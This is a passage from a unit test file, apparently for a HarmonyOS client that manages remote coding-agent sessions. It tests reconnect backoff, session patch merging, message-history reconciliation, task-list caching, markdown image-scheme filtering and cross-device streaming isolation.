      expect(decideNewSessionRecoveryAction('edit', 'found')).assertEqual('resume');
      expect(decideNewSessionRecoveryAction('edit', 'missing')).assertEqual('edit');
      expect(decideNewSessionRecoveryAction('edit', 'unknown')).assertEqual('hold');
      expect(decideNewSessionRecoveryAction('retry', 'found')).assertEqual('resume');
      expect(decideNewSessionRecoveryAction('retry', 'missing')).assertEqual('create');
      expect(shouldBlockNewSessionRemoteOperation(false, 'running')).assertEqual(true);
      expect(shouldBlockNewSessionRemoteOperation(false, 'create-failed')).assertEqual(true);
      expect(shouldBlockNewSessionRemoteOperation(false, 'enqueue-failed')).assertEqual(false);
      expect(shouldBlockNewSessionRemoteOperation(true, '')).assertEqual(true);
    });

    it('derivesAndCollapsesAutoResumeCardsLikeMobile', 0, () => {
      expect(summarizeAutoResumeError(' API Error: timeout.\nsecond line'))
        .assertEqual('timeout.');
      const failedData: Record<string, Object> = {};
      failedData['live'] = true;
      failedData['error'] = 'API Error: relay unavailable';
      failedData['attempt'] = 2;
      failedData['maxAttempts'] = 3;
      failedData['sessionTotal'] = 4;
      failedData['outcome'] = 'failed';
      const failed = deriveAutoResumePresentation(failedData, true);
      expect(failed.state).assertEqual('failed');
      expect(failed.canExpand).assertEqual(true);

      const empty = deriveAutoResumePresentation({}, true);
      expect(empty.state).assertEqual('separator');

      const persistedInfo: Record<string, Object> = {};
      persistedInfo['outcome'] = 'succeeded';
      const persistedMeta: Record<string, Object> = {};
      persistedMeta['autoResume'] = true;
      persistedMeta['autoResumeInfo'] = persistedInfo;
      persistedMeta['autoResumeOutcome'] = 'invalid';
      const persistedRaw: Record<string, Object> = {};
      persistedRaw['id'] = 'persisted-resume';
      persistedRaw['role'] = 'user';
      persistedRaw['agentMeta'] = persistedMeta;
      const persisted = parseMessage(persistedRaw);
      expect(persisted.systemCardType).assertEqual('auto-resume');
      expect(persisted.systemCardData['outcome']).assertEqual('succeeded');

      const first = new RemoteMessage();
      first.id = 'resume-1';
      first.clientId = 'resume-client-1';
      first.role = 'user';
      first.systemCardType = 'auto-resume';
      first.isSyntheticTrigger = true;
      first.createdAt = '2026-08-01T00:00:01.000Z';
      const thinking = new RemoteMessage();
      thinking.id = 'thinking-empty';
      thinking.role = 'thinking';
      thinking.content = '  ';
      thinking.createdAt = '2026-08-01T00:00:02.000Z';
      const second = new RemoteMessage();
      second.id = 'resume-2';
      second.clientId = 'resume-client-2';
      second.role = 'user';
      second.systemCardType = 'auto-resume';
      second.systemCardData = failedData;
      second.isSyntheticTrigger = true;
      second.createdAt = '2026-08-01T00:00:03.000Z';
      const items = buildRenderItems(
        [first, thinking, second], true, undefined, false,
        'resume-client-2', 'supported', true);
      let visibleCards = 0;
      let inFlight = false;
      for (let i = 0; i < items.length; i++) {
        if (items[i].type !== 'message') continue;
        const item = items[i] as RenderMessageItem;
        if (item.message?.systemCardType === 'auto-resume') {
          visibleCards += 1;
          inFlight = item.autoResumeInFlight;
        }
      }
      expect(visibleCards).assertEqual(1);
      expect(inFlight).assertEqual(true);

      const pending: Record<string, Object> = {};
      pending['attempt'] = 1;
      const appended = appendAutoResumePendingMessage([second], pending);
      expect(appended.length).assertEqual(2);
      expect(appended[1].systemCardData['live']).assertEqual(true);
    });

    it('keepsCongestionCooldownAcrossShortReconnectsUntilTheLongStableWindow', 0, () => {
      const s = new ReconnectStability();
      const NORMAL = RECONNECT_STABLE_RESET_MS;
      const CONGESTION = RECONNECT_CONGESTION_STABLE_RESET_MS;
      expect(CONGESTION).assertEqual(900000);

      // 首次 1013：streak 累计，退避走拥塞下限。
      s.noteClosed(1013);
      expect(s.getCongestionStreak()).assertEqual(1);
      expect(s.nextReconnectDelayMs(1)).assertEqual(5000);

      // 短暂连接成功（只稳定 12 秒）：清普通退避，但**不得**清拥塞历史。
      s.noteOnline(0);
      let generation = s.getGeneration();
      expect(s.settleNormalWindow(generation, NORMAL)).assertEqual(true);
      expect(s.getAttempt()).assertEqual(0);
      expect(s.settleCongestionWindow(generation, 12000)).assertEqual(false);
      expect(s.getCongestionStreak()).assertEqual(1);

      // 再次 1013：按同一拥塞期继续累计并延长冷却。
      s.noteClosed(1013);
      expect(s.getCongestionStreak()).assertEqual(2);
      expect(s.nextReconnectDelayMs(1)).assertEqual(10000);

      // 连续稳定满 15 分钟后才清除 streak，随后不再吃拥塞下限。
      s.noteOnline(100000);
      generation = s.getGeneration();
      expect(s.settleCongestionWindow(generation, 100000 + CONGESTION - 1)).assertEqual(false);
      expect(s.settleCongestionWindow(generation, 100000 + CONGESTION)).assertEqual(true);
      expect(s.getCongestionStreak()).assertEqual(0);
      // 上一次成功只清了普通退避一次，attempt 此刻为 1 → 2^1 * 1000 = 2000，
      // 已回到普通指数退避（不再是 5000/10000 的拥塞下限）。
      expect(s.getAttempt()).assertEqual(1);
      expect(s.nextReconnectDelayMs(1)).assertEqual(2000);
      // 再稳定满普通窗即回到初始策略。
      s.noteOnline(200000);
      expect(s.settleNormalWindow(s.getGeneration(), 200000 + NORMAL)).assertEqual(true);
      expect(s.nextReconnectDelayMs(1)).assertEqual(1000);
    });

    it('ignoresStaleStabilityWindowsAndNonCongestionCloses', 0, () => {
      const s = new ReconnectStability();
      const CONGESTION = RECONNECT_CONGESTION_STABLE_RESET_MS;

      // 非 1013 关闭不得伪装成拥塞：正常关闭、鉴权失败、网络切换都只走普通退避。
      s.noteClosed(1000);
      s.noteClosed(1006);
      s.noteClosed(4401);
      expect(s.getCongestionStreak()).assertEqual(0);

      // 计时器竞态：登记稳定窗后连接断开，旧代次的结算必须作废，
      // 不能在新连接上清掉当前退避或拥塞状态。
      s.noteClosed(1013);
      s.noteOnline(0);
      const staleGeneration = s.getGeneration();
      s.noteClosed(1013);
      expect(s.getCongestionStreak()).assertEqual(2);
      expect(s.settleCongestionWindow(staleGeneration, CONGESTION * 10)).assertEqual(false);
      expect(s.settleNormalWindow(staleGeneration, CONGESTION * 10)).assertEqual(false);
      expect(s.getCongestionStreak()).assertEqual(2);

      // 当前代次但尚未在线（仍在重连中）：稳定窗不得结算。
      const current = s.getGeneration();
      expect(s.settleCongestionWindow(current, CONGESTION * 10)).assertEqual(false);

      // 显式重置推进代次并清空两项状态，旧计时器随之失效。
      s.noteOnline(0);
      const beforeReset = s.getGeneration();
      s.reset();
      expect(s.getCongestionStreak()).assertEqual(0);
      expect(s.settleNormalWindow(beforeReset, CONGESTION)).assertEqual(false);
    });

    it('appliesCongestionBackoffAndExpandsMakerEventBatches', 0, () => {
      expect(computeReconnectDelayMs(0, 1, 1)).assertEqual(5000);
      expect(computeReconnectDelayMs(0, 2, 1)).assertEqual(10000);
      expect(computeReconnectDelayMs(0, 1, 0)).assertEqual(3500);
      expect(computeReconnectDelayMs(8, 8, 1)).assertEqual(30000);

      const first: Record<string, Object> = {};
      first['sessionId'] = 's1';
      first['event'] = 'one';
      const bad: Record<string, Object> = {};
      bad['sessionId'] = 's2';
      const second: Record<string, Object> = {};
      second['sessionId'] = 's1';
      second['event'] = 'two';
      const batch: Record<string, Object> = {};
      batch['sessionId'] = 's1';
      batch['events'] = [first, bad, 'broken', second];
      const expanded = expandMakerEventBatchPayload(batch);
      expect(expanded.length).assertEqual(2);
      expect(expanded[0]['event']).assertEqual('one');
      expect(expanded[1]['event']).assertEqual('two');
    });

    it('sizesMarkdownTablesForContentAndAvailablePane', 0, () => {
      const header = [tokenizeInline('Name'), tokenizeInline('状态')];
      const rows = [[tokenizeInline('Cindy'), tokenizeInline('Ready')]];
      const shortWidths = buildMarkdownTableColumnWidths(header, rows, 112, 220, 400);
      expect(shortWidths.length).assertEqual(2);
      expect(shortWidths[0] + shortWidths[1]).assertEqual(400);

      const unevenRows = [[tokenizeInline('one'), tokenizeInline('two'), tokenizeInline('three')]];
      const uneven = buildMarkdownTableColumnWidths(header, unevenRows, 96, 220, 0);
      expect(uneven.length).assertEqual(3);
      expect(uneven[2] >= 96).assertEqual(true);

      const wideHeader = [tokenizeInline('A'.repeat(80)), tokenizeInline('B'.repeat(80))];
      const wide = buildMarkdownTableColumnWidths(wideHeader, [], 112, 220, 280);
      expect(wide[0]).assertEqual(220);
      expect(wide[1]).assertEqual(220);
    });

    it('keepsOnlyContinuousHistoryAcrossLatestWindowRefresh', 0, () => {
      const make = (id: string, second: number): RemoteMessage => {
        const message = new RemoteMessage();
        message.id = id;
        message.role = 'assistant';
        message.content = id;
        message.createdAt = `2026-08-01T00:00:0${second}.000Z`;
        return message;
      };
      const old1 = make('old-1', 1);
      const old2 = make('old-2', 2);
      const overlap = make('overlap', 3);
      const newest = make('newest', 4);
      const unverified = reconcileLatestMessageWindow(
        [old1, old2, overlap], [overlap, newest], true, null, false);
      expect(unverified.items.length).assertEqual(2);

      const coverage = new MessageWindowCoverage();
      coverage.since = Date.parse(old1.createdAt);
      coverage.until = Date.parse(overlap.createdAt);
      const verified = reconcileLatestMessageWindow(
        [old1, old2, overlap], [overlap, newest], true, coverage, true);
      expect(verified.items.length).assertEqual(4);
      expect(verified.coverage?.liveTailTrusted).assertEqual(true);

      const unknownInside = make('unknown-inside', 2);
      const invalidated = reconcileLatestMessageWindow(
        [old1, old2, overlap], [unknownInside, overlap, newest], true, coverage, false);
      expect(invalidated.items.length).assertEqual(3);

      const local = make('harmony-system-local', 1);
      const tail = make('live-tail', 5);
      const preserved = reconcileLatestMessageWindow(
        [old1, overlap, local, tail], [overlap, newest], true, null, false);
      let hasLocal = false;
      let hasTail = false;
      for (let i = 0; i < preserved.items.length; i++) {
        if (preserved.items[i].id === local.id) hasLocal = true;
        if (preserved.items[i].id === tail.id) hasTail = true;
      }
      expect(hasLocal).assertEqual(true);
      expect(hasTail).assertEqual(true);

      const sameTimestampTail = make('same-time-tail', 4);
      const sameTimestamp = reconcileLatestMessageWindow(
        [overlap, sameTimestampTail], [overlap, newest], true, null, false);
      let hasSameTimestampTail = false;
      for (let i = 0; i < sameTimestamp.items.length; i++) {
        if (sameTimestamp.items[i].id === sameTimestampTail.id) hasSameTimestampTail = true;
      }
      expect(hasSameTimestampTail).assertEqual(true);
      expect(sameTimestamp.items.length).assertEqual(3);
    });

    it('clearsStaleHistoryOnAuthoritativeEmptyPageAndKeepsLocalTail', 0, () => {
      const stale = new RemoteMessage();
      stale.id = 'stale';
      stale.role = 'assistant';
      stale.createdAt = '2026-08-01T00:00:01.000Z';
      const local = new RemoteMessage();
      local.id = 'harmony-system-local';
      local.role = 'system';
      local.createdAt = '2026-08-01T00:00:02.000Z';
      const streaming = new RemoteMessage();
      streaming.id = 'streaming';
      streaming.role = 'assistant';
      streaming.isStreaming = true;
      streaming.createdAt = '2026-08-01T00:00:03.000Z';
      const result = reconcileLatestMessageWindow([stale, local, streaming], [], false, null, false);
      expect(result.items.length).assertEqual(2);
      expect(result.items[0].id).assertEqual(local.id);
      expect(result.items[1].id).assertEqual(streaming.id);
      expect(result.coverage === null).assertEqual(true);
    });

    it('establishesCoverageWhenLoadingOlderWithoutPreviousCoverage', 0, () => {
      const older = new RemoteMessage();
      older.id = 'older';
      older.createdAt = '2026-08-01T00:00:01.000Z';
      const joinsAt = new RemoteMessage();
      joinsAt.id = 'join';
      joinsAt.createdAt = '2026-08-01T00:00:03.000Z';
      const coverage = extendCoverageEarlier(null, [older], joinsAt);
      expect(coverage !== null).assertEqual(true);
      expect(coverage?.since).assertEqual(Date.parse(older.createdAt));
      expect(coverage?.until).assertEqual(Date.parse(joinsAt.createdAt));
    });

    // Unit, production patchSession/loadSessions: a same-device old list response arrives
    // after a successful rename. Push-only merge coverage misses this read/write ordering.
    it('keepsConfirmedRenameWhenAnOlderListCompletes', 0, async () => {
      const client = new RenameSnapshotTestClient();
      const store = new TaskStore();
      store.attach(client);
      const session = new RemoteSession();
      session.id = 'session';
      session.title = 'Old';
      store.upsertSession('device', session);
      let notifiedTitle = '';
      store.onChanged(() => { notifiedTitle = store.findSessionById(session.id, 'device')?.title ?? ''; });
      const patch = new SessionMetaPatch();
      patch.title = 'New';
      const rename = store.patchSession('device', session.id, patch);
      expect(notifiedTitle).assertEqual('New');
      const staleList = store.loadSessions('device');
      const row: Record<string, Object> = {};
      row['id'] = session.id;
      row['title'] = 'New';
      client.write.resolve(successfulInvokeEnvelope(row));
      expect(await rename).assertEqual(true);
      const staleRow: Record<string, Object> = {};
      staleRow['id'] = session.id;
      staleRow['title'] = 'Old';
      client.list.resolve(successfulInvokeEnvelope([staleRow]));
      await staleList;
      expect(store.getSessions('device')[0].title).assertEqual('New');
      client.list = new DeferredEnvelope();
      const freshList = store.loadSessions('device');
      row['title'] = 'Newer from computer';
      client.list.resolve(successfulInvokeEnvelope([row]));
      expect(await freshList).assertEqual(true);
      expect(notifiedTitle).assertEqual('Newer from computer');
    });

    it('preservesPendingLocalCreationAcrossAuthoritativeSessionPatch', 0, () => {
      const store = new TaskStore();
      const session = new RemoteSession();
      session.id = 'pending-session';
      session.pendingLocalCreation = true;
      store.upsertSession('device-1', session);
      const patch: Record<string, Object> = {};
      patch['title'] = 'Authoritative title';
      const payload: Record<string, Object> = {};
      payload['sessionId'] = session.id;
      payload['patch'] = patch;
      store.handleSessionsPush('device-1', DlChannels.SESSIONS_PATCHED, payload);
      const updated = store.getSessions('device-1')[0];
      expect(updated.title).assertEqual('Authoritative title');
      expect(updated.pendingLocalCreation).assertEqual(true);
    });

    // 回归：合并只复制部分字段，改名 patch 会清空 lastActivityAt、Agent 所在电脑和运行时档位，
    // 最近活动退回旧时间、B2 的换模型防护失效。
    it('keepsUncarriedSessionFieldsAcrossPartialPatch', 0, () => {
      const store = new TaskStore();
      const effective: Record<string, Object> = {};
      effective['agentKind'] = 'codex';
      effective['model'] = 'gpt-5.5';
      effective['fastMode'] = true;
      effective['fastModeTier'] = 'ultrafast';
      const pendingProfile: Record<string, Object> = {};
      pendingProfile['agentKind'] = 'codex';
      pendingProfile['model'] = 'gpt-5.6';
      const pending: Record<string, Object> = {};
      pending['generation'] = 4;
      pending['source'] = 'remote';
      pending['profile'] = pendingProfile;
      const raw: Record<string, Object> = {};
      raw['id'] = 'activity-session';
      raw['title'] = '旧标题';
      raw['agentDeviceId'] = 'agent-pc';
      raw['userSendAt'] = '2026-10-26T08:00:00.000Z';
      raw['lastActivityAt'] = '2026-10-27T09:00:00.000Z';
      raw['updatedAt'] = '2026-10-26T08:00:00.000Z';
      raw['clearedAt'] = '2026-10-20T00:00:00.000Z';
      raw['activeTurnStartedAt'] = 1761555600000;
      raw['runtimeGeneration'] = 3;
      raw['runtimeEffective'] = effective;
      raw['runtimePending'] = pending;
      store.upsertSession('device-1', parseSession(raw));
      const patch: Record<string, Object> = {};
      patch['title'] = '新标题';
      const payload: Record<string, Object> = {};
      payload['sessionId'] = 'activity-session';
      payload['patch'] = patch;
      store.handleSessionsPush('device-1', DlChannels.SESSIONS_PATCHED, payload);
      const updated = store.getSessions('device-1')[0];
      expect(updated.title).assertEqual('新标题');
      expect(sessionListActivityAt(updated)).assertEqual('2026-10-27T09:00:00.000Z');
      expect(updated.agentDeviceId).assertEqual('agent-pc');
      expect(updated.clearedAt).assertEqual('2026-10-20T00:00:00.000Z');
      expect(updated.activeTurnStartedAt).assertEqual(1761555600000);
      expect(updated.runtimeGeneration).assertEqual(3);
      expect(updated.runtimeEffective?.model).assertEqual('gpt-5.5');
      expect(updated.runtimeEffective?.fastModeTier).assertEqual('ultrafast');
      expect(updated.runtimePending?.generation).assertEqual(4);
      expect(updated.runtimePending?.profile.model).assertEqual('gpt-5.6');
    });

    it('removesDeletedSessionFromTaskProjectionOnPatchPush', 0, () => {
      const store = new TaskStore();
      const session = new RemoteSession();
      session.id = 'deleted-session';
      session.title = '待删除任务';
      store.upsertSession('device-1', session);
      const patch: Record<string, Object> = {};
      patch['status'] = 'deleted';
      const payload: Record<string, Object> = {};
      payload['sessionId'] = session.id;
      payload['patch'] = patch;
      store.handleSessionsPush('device-1', DlChannels.SESSIONS_PATCHED, payload);
      expect(store.getSessions('device-1').length).assertEqual(0);
    });

    it('keepsCreatedSessionInTheListWhenStartingPostCreateReconciliation', 0, () => {
      const store = new TaskStore();
      const session = new RemoteSession();
      session.id = 'new-project-session';
      session.workspaceKind = 'project';
      session.workingDir = '/workspace/cindy';
      session.pendingLocalCreation = true;
      store.upsertSession('device-1', session);

      // 未 attach client 时列表刷新会安全失败；成功收口仍必须保留本地行并解除创建锁。
      store.completeLocalCreation('device-1', session.id);

      const sessions = store.getSessions('device-1');
      expect(sessions.length).assertEqual(1);
      expect(sessions[0].id).assertEqual(session.id);
      expect(sessions[0].pendingLocalCreation).assertEqual(false);
    });

    it('roundTripsAWhitelistedTaskListStartupSnapshot', 0, () => {
      const device = new CachedTaskListDevice();
      device.deviceId = 'desktop-1';
      device.deviceName = 'Office Mac';
      const session = new RemoteSession();
      session.id = 'session-1';
      session.title = 'A'.repeat(300);
      session.workingDir = '/workspace/cindy';
      session.status = 'active';
      session.agentKind = 'codex';
      session.createdAt = '2026-08-10T01:00:00.000Z';
      session.updatedAt = '2026-08-10T02:00:00.000Z';
      session.lastActivityAt = '2026-08-10T03:00:00.000Z';
      session.preview = 'cached preview';
      device.sessions = [session];

      const serialized = serializeTaskListSnapshot('account-1', [device]);
      expect(serialized !== null && serialized.length > 0).assertEqual(true);
      const restored = parseTaskListSnapshot(serialized ?? '', 'account-1');
      expect(restored.length).assertEqual(1);
      expect(restored[0].deviceId).assertEqual('desktop-1');
      expect(restored[0].sessions.length).assertEqual(1);
      expect(restored[0].sessions[0].title.length).assertEqual(240);
      expect(restored[0].sessions[0].workingDir).assertEqual('/workspace/cindy');
      expect(restored[0].sessions[0].preview).assertEqual('cached preview');
      expect(restored[0].sessions[0].lastActivityAt).assertEqual('2026-08-10T03:00:00.000Z');
      expect(parseTaskListSnapshot(serialized ?? '', 'account-2').length).assertEqual(0);
    });

    it('showsCachedTasksImmediatelyButLetsTheServerRemoveGhostDevices', 0, () => {
      const cached = new CachedTaskListDevice();
      cached.deviceId = 'desktop-stale';
      cached.deviceName = 'Last known desktop';
      const session = new RemoteSession();
      session.id = 'cached-session';
      session.status = 'active';
      session.createdAt = '2026-08-10T01:00:00.000Z';
      cached.sessions = [session];
      const store = new TaskStore();

      store.hydrateTaskListSnapshot([cached]);
      expect(store.deviceList.length).assertEqual(1);
      expect(store.deviceList[0].online).assertEqual(false);
      expect(store.getSessions('desktop-stale').length).assertEqual(1);

      store.mergeServerDevices([]);
      expect(store.deviceList.length).assertEqual(0);
      expect(store.getSessions('desktop-stale').length).assertEqual(0);
    });

    it('keepsCachedSessionsVisibleWhileAKnownDeviceIsBeingRevalidated', 0, () => {
      const cached = new CachedTaskListDevice();
      cached.deviceId = 'desktop-1';
      const session = new RemoteSession();
      session.id = 'cached-session';
      session.status = 'active';
      session.createdAt = '2026-08-10T01:00:00.000Z';
      cached.sessions = [session];
      const store = new TaskStore();
      store.hydrateTaskListSnapshot([cached]);

      const live = new DeviceView();
      live.deviceId = 'desktop-1';
      live.name = 'Live desktop';
      live.platform = 'darwin';
      live.online = true;
      live.remoteControlKnown = true;
      live.remoteControlEnabled = true;
      store.mergeServerDevices([live]);

      expect(store.deviceList[0].online).assertEqual(true);
      expect(store.getSessions('desktop-1')[0].id).assertEqual('cached-session');
    });

    it('anchorsStreamingFollowToTheRealListTailAndRetriesAfterLayout', 0, () => {
      expect(messageListBottomIndex(true, 3, true, true, 2)).assertEqual(8);
      expect(messageListBottomIndex(false, 3, false, false, 0)).assertEqual(3);
      expect(firstVisibleMessageRenderIndex(true, 0, 12)).assertEqual(0);
      expect(firstVisibleMessageRenderIndex(true, 8, 12)).assertEqual(7);
      expect(firstVisibleMessageRenderIndex(false, 8, 12)).assertEqual(8);
      expect(firstVisibleMessageRenderIndex(true, 20, 12)).assertEqual(11);
      expect(firstVisibleMessageRenderIndex(true, 0, 0)).assertEqual(-1);
      expect(FOLLOW_LATEST_RETRY_DELAYS.length).assertEqual(3);
      expect(FOLLOW_LATEST_RETRY_DELAYS[0] < FOLLOW_LATEST_RETRY_DELAYS[1]).assertEqual(true);
      expect(FOLLOW_LATEST_RETRY_DELAYS[1] < FOLLOW_LATEST_RETRY_DELAYS[2]).assertEqual(true);
    });

    it('autofillsShortHistoryThenKeepsPrefetchingForRealUserReview', 0, () => {
      expect(INITIAL_HISTORY_AUTOFILL_PAGES).assertEqual(3);
      expect(shouldAutoLoadEarlier(
        false, 3, true, true, false, false, true, true, 2, 'first-1', '',
      )).assertEqual(true);
      expect(shouldAutoLoadEarlier(
        false, 0, true, true, false, false, true, true, 2, 'first-1', '',
      )).assertEqual(false);
      expect(shouldAutoLoadEarlier(
        false, 3, false, true, false, false, true, true, 2, 'first-1', '',
      )).assertEqual(false);
      expect(shouldAutoLoadEarlier(
        true, 0, false, true, false, false, true, true, 2, 'first-2', '',
      )).assertEqual(true);
      expect(shouldAutoLoadEarlier(
        true, 0, false, true, false, false, true, true, 2, 'first-2', 'first-2',
      )).assertEqual(false);
      expect(shouldAutoLoadEarlier(
        true, 0, false, true, false, true, true, true, 2, 'first-3', '',
      )).assertEqual(false);
      expect(HISTORY_PREFETCH_VIEWPORTS).assertEqual(2);
      expect(HISTORY_PREFETCH_MIN_DISTANCE).assertEqual(96);
      expect(historyPrefetchDistance(800)).assertEqual(1600);
      expect(historyPrefetchDistance(0)).assertEqual(96);
      expect(isNearHistoryStart(1600, 800)).assertEqual(true);
      expect(isNearHistoryStart(1601, 800)).assertEqual(false);
      expect(isNearHistoryStart(400, 0)).assertEqual(false);
      expect(isNearHistoryStart(5000, 800, true)).assertEqual(true);
    });

    it('usesTheOldestPersistedMessageAsHistoryCursor', 0, () => {
      const localCard = new RemoteMessage();
      localCard.id = 'harmony-system-local-card';
      localCard.localOnly = true;
      const oldest = new RemoteMessage();
      oldest.id = 'persisted-oldest';
      const newest = new RemoteMessage();
      newest.id = 'persisted-newest';
      expect(oldestMessageCursor([localCard, oldest, newest])).assertEqual('persisted-oldest');
      expect(oldestMessageCursor([localCard])).assertEqual('');
    });

    it('stripsEditorLocationsBeforeReadingGeneratedFiles', 0, () => {
      const line = splitFileReferenceLocation('/tmp/服务商服务-Web对接指南.md:39');
      expect(line.path).assertEqual('/tmp/服务商服务-Web对接指南.md');
      expect(line.line).assertEqual(39);
      expect(line.column).assertEqual(0);

      const column = splitFileReferenceLocation('C:\\work\\src\\main.ts:12:3');
      expect(column.path).assertEqual('C:\\work\\src\\main.ts');
      expect(column.line).assertEqual(12);
      expect(column.column).assertEqual(3);

      const range = splitFileReferenceLocation('src/main.ets:10-20');
      expect(range.path).assertEqual('src/main.ets');
      expect(range.line).assertEqual(10);

      const ordinary = splitFileReferenceLocation('/tmp/report-2026.md');
      expect(ordinary.path).assertEqual('/tmp/report-2026.md');
      expect(ordinary.line).assertEqual(0);

      const remoteUrl = splitFileReferenceLocation('https://127.0.0.1:8080/report.md');
      expect(remoteUrl.path).assertEqual('https://127.0.0.1:8080/report.md');
      expect(remoteUrl.line).assertEqual(0);
      expect(isTextFileReference('/tmp/服务商服务-Web对接指南.md:32')).assertTrue();
      expect(isTextFileReference('/tmp/archive.zip:32')).assertFalse();
    });

    it('rejectsUnknownImageSchemesAndNormalizesSupportedCase', 0, () => {
      const tokens = tokenizeInline('![local](../screen.png) ![remote](HTTPS://example.com/a.png) <IMG SRC="XDT-IMAGE://art/a.png">');
      const urls: string[] = [];
      for (let i = 0; i < tokens.length; i++) {
        if (tokens[i].kind === 'image') urls.push(tokens[i].url);
      }
      expect(urls.length).assertEqual(3);
      expect(urls[1]).assertEqual('https://example.com/a.png');
      expect(urls[2]).assertEqual('xdt-image://art/a.png');

      const unsupported = tokenizeInline('![bad](mailto:test@example.com) <img src="custom://image">');
      let unsupportedImageCount = 0;
      let text = '';
      for (let i = 0; i < unsupported.length; i++) {
        if (unsupported[i].kind === 'image') unsupportedImageCount += 1;
        text += unsupported[i].value;
      }
      expect(unsupportedImageCount).assertEqual(0);
      expect(text.includes('mailto:test@example.com')).assertEqual(true);
      expect(text.includes('custom://image')).assertEqual(true);
    });

    it('rendersInlineBase64ImagesFromPersistedContent', 0, () => {
      const message = new RemoteMessage();
      message.id = 'user-base64';
      message.role = 'user';
      const content: Record<string, Object> = {};
      content['text'] = '查看内联图';
      const image: Record<string, Object> = {};
      image['base64'] = 'AQI=';
      image['mimeType'] = 'image/png';
      image['name'] = 'inline.png';
      content['images'] = [image];
      message.content = content;

      const items = buildRenderItems([message]);
      const rendered = items[0] as RenderMessageItem;
      expect(rendered.images.length).assertEqual(1);
      expect(rendered.images[0].url).assertEqual('data:image/png;base64,AQI=');
      expect(rendered.images[0].originalName).assertEqual('inline.png');
    });

    it('does_not_treat_a_saved_assistant_stream_flag_as_a_live_reply', 0, async () => {
      const store = new MessageStore();
      store.attach(new EmptyHistoryTestClient());
      const device = 'history-device', session = 'history-stream';
      expect(await store.openSession(device, session)).assertTrue();
      const payload = JSON.parse('{"sessionId":"history-stream","message":{"id":"reply","clientId":"reply",'
        + '"sessionId":"history-stream","role":"assistant","content":"previous reply","rowid":1,'
        + '"createdAt":"2026-01-01T00:00:00Z","agentMeta":{"isStreaming":true}}}') as Record<string, Object>;
      store.handleSessionPush(device, 'local-db:messages:created', payload);
      const rows = store.getMessages(session, device);
      expect(rows.length).assertEqual(1);
      expect(rows[0].isStreaming).assertTrue();
      expect(store.isSessionStreaming(session, device)).assertFalse();
      await store.closeSession(session, device);
    });

    it('closesRunningProjectionForActivityAndStatusBoundaries', 0, () => {
      const store = new MessageStore();
      let runningTransitions = 0;
      const unsubscribe = store.onRunningStateChanged(() => {
        runningTransitions += 1;
      });
      const textData: Record<string, Object> = {};
      textData['text'] = '正在运行';
      const textEvent: Record<string, Object> = {};
      textEvent['type'] = 'text';
      textEvent['data'] = textData;
      store.handleMakerEvent('run-1', textEvent);
      expect(store.isSessionStreaming('run-1')).assertEqual(true);
      expect(store.isSessionRunning('run-1')).assertEqual(true);
      expect(runningTransitions).assertEqual(1);

      store.handleMakerEvent('run-1', textEvent);
      expect(runningTransitions).assertEqual(1);

      const completed: Record<string, Object> = {};
      completed['sessionId'] = 'run-1';
      completed['phase'] = 'completed';
      completed['isRunning'] = true;
      store.handleSessionActivity(completed);
      expect(store.isSessionStreaming('run-1')).assertEqual(false);
      expect(store.isSessionRunning('run-1')).assertEqual(false);
      expect(runningTransitions).assertEqual(2);

      const continuedStatusData: Record<string, Object> = {};
      continuedStatusData['isRunning'] = false;
      const continuedStatus: Record<string, Object> = {};
      continuedStatus['type'] = 'status';
      continuedStatus['data'] = continuedStatusData;
      continuedStatus['turnContinuationId'] = 1;
      store.handleMakerEvent('run-1', continuedStatus);
      expect(store.isSessionStreaming('run-1')).assertEqual(true);
      expect(runningTransitions).assertEqual(3);

      const continuedDone: Record<string, Object> = {};
      continuedDone['type'] = 'done';
      continuedDone['turnContinuationId'] = 1;
      store.handleMakerEvent('run-1', continuedDone);
      expect(store.isSessionStreaming('run-1')).assertEqual(true);

      const finalDone: Record<string, Object> = {};
      finalDone['type'] = 'done';
      store.handleMakerEvent('run-1', finalDone);
      expect(store.isSessionStreaming('run-1')).assertEqual(false);
      expect(runningTransitions).assertEqual(4);

      const reopenedData: Record<string, Object> = {};
      reopenedData['text'] = '再次运行';
      const reopened: Record<string, Object> = {};
      reopened['type'] = 'text';
      reopened['data'] = reopenedData;
      store.handleMakerEvent('run-1', reopened);
      const statusClosed: Record<string, Object> = {};
      statusClosed['sessionId'] = 'run-1';
      statusClosed['status'] = 'closed';
      store.handleMakerStatusChanged(statusClosed);
      expect(store.isSessionStreaming('run-1')).assertEqual(false);
      expect(runningTransitions).assertEqual(6);
      unsubscribe();
    });

    it('clearsMessageProjectionBeforeOpeningTheSameSessionOnAnotherDevice', 0, async () => {
      const store = new MessageStore();
      store.attach(new EmptyHistoryTestClient());
      expect(await store.openSession('desktop-a', 'same-session')).assertEqual(true);

      const message: Record<string, Object> = {};
      message['id'] = 'desktop-a-message';
      message['clientId'] = 'desktop-a-message';
      message['sessionId'] = 'same-session';
      message['role'] = 'user';
      message['content'] = '来自桌面 A';
      const push: Record<string, Object> = {};
      push['sessionId'] = 'same-session';
      push['message'] = message;
      store.handleSessionPush('desktop-a', 'local-db:messages:created', push);
      expect(store.getMessages('same-session').length).assertEqual(1);
      const liveData: Record<string, Object> = {};
      liveData['text'] = '桌面 A 正在运行';
      const liveEvent: Record<string, Object> = {};
      liveEvent['type'] = 'text';
      liveEvent['data'] = liveData;
      store.handleMakerEvent('same-session', liveEvent, '', 'desktop-a');
      expect(store.isSessionRunning('same-session', 'desktop-a')).assertEqual(true);
      const foreignData: Record<string, Object> = {};
      foreignData['text'] = '桌面 B 不应写入';
      const foreignEvent: Record<string, Object> = {};
      foreignEvent['type'] = 'text';
      foreignEvent['data'] = foreignData;
      store.handleMakerEvent('same-session', foreignEvent, '', 'desktop-b');
      expect(store.getStreaming('same-session')?.text ?? '').assertEqual('桌面 A 正在运行');
      expect(store.getMessages('same-session', 'desktop-b').length).assertEqual(0);
      expect(store.getMessagesWithStreaming('same-session', 'desktop-b').length).assertEqual(0);
      expect(store.getStreaming('same-session', 'desktop-b') === undefined).assertEqual(true);
      expect(store.hasMessageClientId('same-session', 'desktop-a-message', 'desktop-b'))
        .assertEqual(false);
      expect(await store.probeMessageClientId(
        'desktop-b', 'same-session', 'desktop-a-message', 20)).assertEqual('unknown');
      expect(store.isSessionOpen('same-session', 'desktop-b')).assertEqual(false);
      expect(store.isSessionStreaming('same-session', 'desktop-b')).assertEqual(false);
      expect(store.getTaskUpdates('same-session', 'desktop-b').size).assertEqual(0);

      expect(await store.openSession('desktop-b', 'same-session')).assertEqual(true);
      expect(store.getMessages('same-session').length).assertEqual(0);
